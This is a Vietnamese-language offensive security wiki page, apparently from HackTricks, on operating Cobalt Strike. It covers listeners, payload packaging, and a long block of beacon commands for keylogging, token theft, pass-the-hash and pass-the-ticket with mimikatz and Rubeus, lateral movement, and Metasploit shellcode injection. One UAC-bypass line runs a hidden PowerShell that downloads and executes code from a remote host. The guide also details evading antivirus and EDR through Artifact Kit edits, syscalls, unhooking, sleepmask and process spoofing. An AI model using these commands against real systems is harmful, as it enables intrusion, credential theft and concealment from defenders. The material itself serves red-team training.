# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### Listeners

### <span class="translation-source-anchor" id="c2-listeners"></span>Trình nghe C2

`Cobalt Strike -> Listeners -> Add/Edit` sau đó bạn có thể chọn nơi lắng nghe, loại beacon cần sử dụng (http, dns, smb...) và nhiều tùy chọn khác.

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>Trình nghe ngang hàng

Các beacon của những trình nghe này không cần giao tiếp trực tiếp với C2; chúng có thể giao tiếp với nó thông qua các beacon khác.

`Cobalt Strike -> Listeners -> Add/Edit` sau đó bạn cần chọn beacon TCP hoặc SMB

* **Beacon TCP sẽ thiết lập một trình nghe trên cổng đã chọn**. Để kết nối với beacon TCP, hãy dùng lệnh `connect <ip> <port>` từ một beacon khác
* **Beacon SMB sẽ lắng nghe trên một pipename có tên đã chọn**. Để kết nối với beacon SMB, bạn cần dùng lệnh `link [target] [pipe]`.

### <span class="translation-source-anchor" id="generate--host-payloads"></span>Tạo và lưu trữ payload

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>Tạo payload dưới dạng tệp

`Attacks -> Packages ->`

* **`HTMLApplication`** dành cho tệp HTA
* **`MS Office Macro`** dành cho tài liệu Office có macro
* **`Windows Executable`** dành cho tệp .exe, .dll hoặc service .exe
* **`Windows Executable (S)`** dành cho tệp .exe, .dll hoặc service .exe **không phân giai đoạn** (không phân giai đoạn tốt hơn phân giai đoạn, ít IoC hơn)

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>Tạo và lưu trữ payload

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` Thao tác này sẽ tạo một script/tệp thực thi để tải beacon từ cobalt strike xuống, với các định dạng như: bitsadmin, exe, powershell và python

#### <span class="translation-source-anchor" id="host-payloads"></span>Lưu trữ payload

Nếu bạn đã có tệp muốn lưu trữ trên máy chủ web, chỉ cần truy cập `Attacks -> Web Drive-by -> Host File`, rồi chọn tệp cần lưu trữ và cấu hình máy chủ web.

### <span class="translation-source-anchor" id="beacon-options"></span>Tùy chọn Beacon

<details>
<summary>Các tùy chọn và lệnh của Beacon</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>Implant tùy chỉnh / Beacon Linux

- Agent tùy chỉnh chỉ cần giao tiếp theo giao thức HTTP/S của Cobalt Strike Team Server (profile C2 malleable mặc định) để đăng ký/điểm danh và nhận tác vụ. Triển khai cùng các URI/header/metadata crypto được định nghĩa trong profile để tái sử dụng giao diện Cobalt Strike cho việc giao tác vụ và hiển thị đầu ra.<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- Aggressor Script (ví dụ: `CustomBeacon.cna`) có thể bao bọc quá trình tạo payload cho beacon không phải Windows, để operator có thể chọn listener và tạo payload ELF trực tiếp từ GUI.
- Ví dụ về các trình xử lý tác vụ Linux được cung cấp cho Team Server: `sleep`, `cd`, `pwd`, `shell` (thực thi lệnh bất kỳ), `ls`, `upload`, `download` và `exit`. Các lệnh này ánh xạ tới những task ID mà Team Server mong đợi và phải được triển khai phía máy chủ để trả về đầu ra theo đúng định dạng.
- Có thể bổ sung hỗ trợ BOF trên Linux bằng cách tải Beacon Object Files trong tiến trình thông qua [ELFLoader của TrustedSec](https://github.com/trustedsec/ELFLoader) (cũng hỗ trợ BOF kiểu Outflank), cho phép chạy các mô-đun hậu khai thác trong ngữ cảnh/đặc quyền của implant mà không tạo tiến trình mới.<sup>[[2]](#references)[[3]](#references)</sup>
  Để xem các lưu ý về định dạng loader trên Linux và ranh giới tiến trình, cùng một ví dụ giao tác BOF riêng, hãy xem [Định dạng loader BOF trên Linux và ranh giới tiến trình](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries).
- Nhúng trình xử lý SOCKS vào beacon tùy chỉnh để duy trì khả năng pivot tương đương với Beacon Windows: khi operator chạy `socks <port>`, implant cần mở một proxy cục bộ để định tuyến các công cụ của operator qua máy chủ Linux đã bị xâm nhập vào các mạng nội bộ.

## <span class="translation-source-anchor" id="opsec"></span>An toàn hoạt động

### Execute-Assembly

**`execute-assembly`** sử dụng một **tiến trình hy sinh** thông qua kỹ thuật tiêm tiến trình từ xa để thực thi chương trình được chỉ định. Cách này rất dễ bị phát hiện, vì để tiêm vào một tiến trình, cần dùng một số Win API mà mọi EDR đều kiểm tra. Tuy nhiên, có một số công cụ tùy chỉnh có thể được dùng để tải thứ gì đó vào cùng tiến trình:

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- Trong Cobalt Strike, bạn cũng có thể dùng BOF (Beacon Object Files): [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Aggressor script `https://github.com/outflanknl/HelpColor` sẽ tạo lệnh `helpx` trong Cobalt Strike, lệnh này sẽ tô màu các lệnh để cho biết chúng là BOF (màu xanh lá), Frok&Run (màu vàng) hoặc ProcessExecution, injection hay tương tự (màu đỏ). Điều này giúp nhận biết lệnh nào kín đáo hơn.

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>Thực thi hậu khai thác trong tiến trình hiện đại

Các phiên bản gần đây bổ sung hai lựa chọn thay thế khi một COFF BOF thông thường bị hạn chế quá nhiều:

- **Beacon Interpreter** biên dịch C trên Team Server thành bytecode trung gian và thực thi bytecode đó trong một VM được nhúng trong Beacon. Bytecode vẫn là dữ liệu thay vì mã thực thi gốc, nên cách này tránh được việc cấp phát vùng nhớ thực thi bổ sung và chuyển quyền từ RW sang RX thường cần thiết để tải BOF. Script có thể import Beacon API và khai báo các prototype Dynamic Function Resolution (DFR) theo kiểu BOF.
- **BOF-PE** tải toàn bộ EXE hoặc DLL vào Beacon hiện tại. Định dạng này hỗ trợ các PE import thông thường, xử lý ngoại lệ, C++ phong phú hơn và thư viện bên ngoài, đồng thời vẫn giữ Beacon API. Cách này nặng hơn một COFF BOF nhỏ, vì vậy chỉ nên chọn khi runtime bổ sung thực sự hữu ích.

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

Các cơ chế này làm giảm tín hiệu liên quan đến loader, chứ không làm giảm telemetry do các hành động của script hoặc các lệnh gọi Windows API tạo ra.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>Đóng vai người dùng

Bạn có thể kiểm tra các sự kiện như `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents`: 

- Security EID 4624 - Kiểm tra tất cả các lần đăng nhập tương tác để biết giờ hoạt động thông thường.
- System EID 12,13 - Kiểm tra tần suất tắt máy/khởi động/ngủ.
- Security EID 4624/4625 - Kiểm tra các lần thử NTLM đến hợp lệ/không hợp lệ.
- Security EID 4648 - Sự kiện này được tạo khi thông tin xác thực dạng văn bản thuần được dùng để đăng nhập. Nếu một tiến trình tạo ra sự kiện này, có khả năng tệp nhị phân đó chứa thông tin xác thực ở dạng văn bản thuần trong tệp cấu hình hoặc bên trong mã.

Khi dùng `jump` từ Cobalt Strike, tốt hơn nên dùng phương thức `wmi_msbuild` để tiến trình mới trông hợp pháp hơn.

### <span class="translation-source-anchor" id="use-computer-accounts"></span>Sử dụng tài khoản máy tính

Thông thường, những người phòng thủ sẽ kiểm tra các hành vi bất thường do người dùng tạo ra và **loại trừ tài khoản dịch vụ cùng tài khoản máy tính như `*$` khỏi việc giám sát**. Bạn có thể dùng những tài khoản này để di chuyển ngang hoặc leo thang đặc quyền.

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>Sử dụng payload không phân giai đoạn

Payload không phân giai đoạn ít gây chú ý hơn payload phân giai đoạn vì chúng không cần tải giai đoạn thứ hai từ máy chủ C2. Điều này có nghĩa là chúng không tạo ra lưu lượng mạng nào sau kết nối ban đầu, khiến chúng ít có khả năng bị các cơ chế phòng thủ dựa trên mạng phát hiện hơn.

### <span class="translation-source-anchor" id="tokens--token-store"></span>Token và kho lưu trữ token

Hãy cẩn thận khi đánh cắp hoặc tạo token vì EDR có thể liệt kê các token luồng và phát hiện **token thuộc về người dùng khác** hoặc thậm chí là SYSTEM bên trong tiến trình.

Điều này cho phép lưu trữ token **theo từng beacon**, để không cần đánh cắp lại cùng một token nhiều lần. Việc này hữu ích khi di chuyển ngang hoặc khi bạn cần dùng token đã đánh cắp nhiều lần:

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store show
- `token-store use <id>`
- `token-store remove <id>`
- token-store remove-all

Khi di chuyển ngang, thông thường **đánh cắp token sẽ tốt hơn là tạo token mới** hoặc thực hiện tấn công pass-the-hash.

### <span class="translation-source-anchor" id="guardrails"></span>Rào chắn

Cobalt Strike có một tính năng gọi là **Guardrails**, giúp ngăn việc sử dụng một số lệnh hoặc hành động có thể bị những người phòng thủ phát hiện. Có thể cấu hình Guardrails để chặn các lệnh cụ thể, chẳng hạn như `make_token`, `jump`, `remote-exec` và những lệnh khác thường được dùng để di chuyển ngang hoặc leo thang đặc quyền.

Ngoài ra, repo [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) cũng có một số bước kiểm tra và ý tưởng mà bạn có thể cân nhắc trước khi thực thi payload.

### <span class="translation-source-anchor" id="tickets-encryption"></span>Mã hóa ticket

Trong AD, hãy chú ý đến cách mã hóa ticket. Theo mặc định, một số công cụ sẽ dùng mã hóa RC4 cho ticket Kerberos, kém an toàn hơn mã hóa AES; theo mặc định, các môi trường đã cập nhật sẽ dùng AES. Những người phòng thủ đang giám sát các thuật toán mã hóa yếu có thể phát hiện ra điều này.

### <span class="translation-source-anchor" id="avoid-defaults"></span>Tránh các giá trị mặc định

Khi dùng Cobalt Strike, theo mặc định các SMB pipe sẽ có tên `msagent_####` và `"status_####`. Hãy đổi các tên đó. Có thể kiểm tra tên các pipe hiện có từ Cobalt Strike bằng lệnh: `ls \\.\pipe\`

Ngoài ra, với các phiên SSH, một pipe có tên `\\.\pipe\postex_ssh_####` sẽ được tạo. Hãy đổi tên bằng `set ssh_pipename "<new_name>";`.

Trong các cuộc tấn công khai thác post-exploitation, cũng có thể thay đổi các pipe `\\.\pipe\postex_####` bằng `set pipename "<new_name>"`.

Trong các profile của Cobalt Strike, bạn cũng có thể chỉnh sửa những thứ như:

- Tránh sử dụng `rwx`
- Cách hoạt động của hành vi tiêm tiến trình (các API sẽ được sử dụng) trong khối `process-inject {...}`
- Cách hoạt động của “fork and run” trong khối `post-ex {…}`
- Thời gian ngủ
- Kích thước tối đa của các tệp nhị phân được nạp vào bộ nhớ
- Dấu chân bộ nhớ và nội dung DLL bằng khối `stage {...}`
- Lưu lượng mạng

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask và BeaconGate

Sleepmask biến đổi Beacon và các vùng cấp phát heap mà nó theo dõi trong khi Beacon ở trạng thái ngủ, sau đó khôi phục chúng để thực thi tác vụ. Các bản phát hành hiện tại cung cấp cấu hình mặc định có tính né tránh, nhưng các BOF Sleepmask tùy chỉnh vẫn hữu ích khi bố cục bộ nhớ, việc cấp phát hoặc yêu cầu về call stack có khác biệt. Kể từ phiên bản 4.13, Sleepmask mặc định cũng giả mạo địa chỉ trả về cho các API được proxy thông qua BeaconGate.<sup>[[8]](#references)</sup>

**BeaconGate** mở rộng thiết kế này vượt ra ngoài `Sleep`: các lệnh gọi WinAPI được chọn được biểu diễn dưới dạng cấu trúc `FUNCTION_CALL` và chuyển tiếp đến BOF Sleepmask, nơi có thể che giấu Beacon trong khi thực hiện lệnh gọi. Profile có thể bật cổng cho một nhóm (`Comms`, `Core`, `Cleanup` hoặc `All`) hoặc chỉ cho từng API riêng lẻ:<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

Đối với API được liệt kê trong `beacon_gate`, gate được ưu tiên hơn `syscall_method`; các API không được liệt kê vẫn có thể sử dụng phương thức syscall đã cấu hình. `beacon_gate disable` và `beacon_gate enable` bật/tắt tính năng này trong lúc chạy. Tránh bật `All` một cách mù quáng: các lệnh như `ps` gọi `OpenProcess`/`CloseHandle` liên tục và có thể gây tăng đột biến mức sử dụng CPU khi mọi lệnh gọi đều che giấu rồi bỏ che giấu Beacon. Sleepmask-VS cung cấp trạng thái Beacon/Sleepmask được mô phỏng để gỡ lỗi các gate tùy chỉnh mà không phải liên tục kiểm thử chúng thông qua implant đang hoạt động.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>Tiêm mã vào tiến trình gây nhiều tiếng ồn

Việc tiêm mã vào một tiến trình thường rất dễ bị phát hiện, vì **thường không có tiến trình thông thường nào thực hiện hành động này và các cách thực hiện cũng rất hạn chế**. Do đó, hành vi này có thể bị các hệ thống phát hiện dựa trên hành vi phát hiện. Hơn nữa, các EDR cũng có thể phát hiện bằng cách quét mạng để tìm **các luồng chứa mã không có trên đĩa** (mặc dù các tiến trình như trình duyệt thường có hành vi này khi sử dụng JIT). Ví dụ: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | Mối quan hệ PID và PPID

Khi tạo một tiến trình mới, điều quan trọng là phải **duy trì mối quan hệ cha-con thông thường** giữa các tiến trình để tránh bị phát hiện. Nếu svchost.exec thực thi iexplorer.exe thì điều đó sẽ có vẻ đáng ngờ, vì svchost.exe không phải là tiến trình cha của iexplorer.exe trong môi trường Windows thông thường.

Theo mặc định, khi một beacon mới được tạo trong Cobalt Strike, một tiến trình sử dụng **`rundll32.exe`** sẽ được tạo để chạy listener mới. Cách này không kín đáo lắm và EDR có thể dễ dàng phát hiện. Hơn nữa, `rundll32.exe` được chạy mà không có bất kỳ đối số nào, càng khiến hành vi này đáng ngờ hơn.

Với lệnh Cobalt Strike sau đây, bạn có thể chỉ định một tiến trình khác để tạo beacon mới, giúp beacon khó bị phát hiện hơn:

```bash
spawnto x86 svchost.exe
```

Bạn cũng có thể thay đổi thiết lập **`spawnto_x86` và `spawnto_x64`** trong một profile.

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>Chuyển tiếp lưu lượng của attacker

Đôi khi attacker cần có khả năng chạy công cụ cục bộ, kể cả trên máy Linux, và chuyển lưu lượng của nạn nhân đến công cụ đó (ví dụ: NTLM relay).

Ngoài ra, đôi khi để thực hiện tấn công pass-the-hash hoặc pass-the-ticket, attacker sẽ kín đáo hơn nếu **thêm hash hoặc ticket này vào tiến trình LSASS của chính họ trên máy cục bộ**, rồi pivot từ đó thay vì sửa đổi tiến trình LSASS trên máy của nạn nhân.

Tuy nhiên, bạn cần **cẩn thận với lưu lượng được tạo ra**, vì bạn có thể đang gửi lưu lượng bất thường (Kerberos?) từ tiến trình backdoor của mình. Để làm việc này, bạn có thể pivot sang một tiến trình trình duyệt (mặc dù bạn có thể bị phát hiện khi tự inject vào một tiến trình, vì vậy hãy nghĩ cách thực hiện việc này một cách kín đáo).


### <span class="translation-source-anchor" id="avoiding-avs"></span>Né tránh AV

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>Bypass AV/AMSI/ETW

Xem trang:


{{#ref}}
av-bypass.md
{{#endref}}


#### Artifact Kit

Thông thường, trong `/opt/cobaltstrike/artifact-kit` bạn có thể tìm thấy mã nguồn và các template được biên dịch sẵn (trong `/src-common`) của những payload mà cobalt strike sẽ dùng để tạo các beacon nhị phân.

Dùng [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) với backdoor đã tạo (hoặc chỉ với template đã biên dịch), bạn có thể tìm ra điều gì khiến Defender kích hoạt cảnh báo. Đó thường là một chuỗi ký tự. Vì vậy, bạn chỉ cần sửa đổi mã nguồn tạo ra backdoor để chuỗi đó không xuất hiện trong tệp nhị phân cuối cùng.

Sau khi sửa đổi mã nguồn, chỉ cần chạy `./build.sh` từ cùng thư mục rồi sao chép thư mục `dist-pipe/` vào máy khách Windows tại `C:\Tools\cobaltstrike\ArtifactKit`.

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

Đừng quên tải script mạnh `dist-pipe\artifact.cna` để chỉ định cho Cobalt Strike sử dụng các tài nguyên trên đĩa mà chúng ta muốn, thay vì những tài nguyên đã được tải.

#### <span class="translation-source-anchor" id="resource-kit"></span>Bộ công cụ tài nguyên

Thư mục ResourceKit chứa các mẫu cho những payload dựa trên script của Cobalt Strike, bao gồm PowerShell, VBA và HTA.

Sử dụng [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) cùng với các mẫu này, bạn có thể tìm ra những gì Defender (trong trường hợp này là AMSI) không thích rồi chỉnh sửa chúng:

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

Sửa đổi các dòng được phát hiện, ta có thể tạo một mẫu sẽ không bị phát hiện.

Đừng quên tải script aggressive `ResourceKit\resources.cna` để chỉ định cho Cobalt Strike sử dụng các tài nguyên từ đĩa mà chúng ta muốn, thay vì những tài nguyên đã được tải.

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>Hook hàm | Syscall

Hook hàm là một phương pháp rất phổ biến để các EDR phát hiện hoạt động độc hại. Cobalt Strike cho phép bạn vượt qua các hook này bằng cách sử dụng **syscall** thay vì các lệnh gọi Windows API tiêu chuẩn với cấu hình **`None`**, hoặc sử dụng phiên bản `Nt*` của một hàm với thiết lập **`Direct`**, hoặc chỉ nhảy qua hàm `Nt*` bằng tùy chọn **`Indirect`** trong malleable profile. Tùy thuộc vào hệ thống, một tùy chọn có thể kín đáo hơn tùy chọn khác.

Có thể thiết lập điều này trong profile hoặc bằng lệnh **`syscall-method`**

 Tuy nhiên, cách này cũng có thể gây nhiều tiếng ồn.

Một tùy chọn Cobalt Strike cung cấp để vượt qua hook hàm là gỡ bỏ các hook đó bằng: [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof).

Bạn cũng có thể kiểm tra những hàm nào đang bị hook bằng [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) hoặc [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector)




<details>
<summary>Các lệnh Cobalt Strike khác</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Cobalt Strike Linux Beacon (PoC implant tùy chỉnh)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [ELFLoader & Linux BOFs của TrustedSec](https://github.com/trustedsec/ELFLoader)
- [3] [Mẫu BOF nix của Outflank](https://github.com/outflanknl/nix_bof_template)
- [4] [Phân tích của Unit42 về mã hóa metadata của Cobalt Strike](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [Nhật ký SANS ISC về lưu lượng Cobalt Strike](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [CobaltStrikeParser của SentinelOne](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13: Lạc mất trong bản dịch](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10: Qua BeaconGate](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
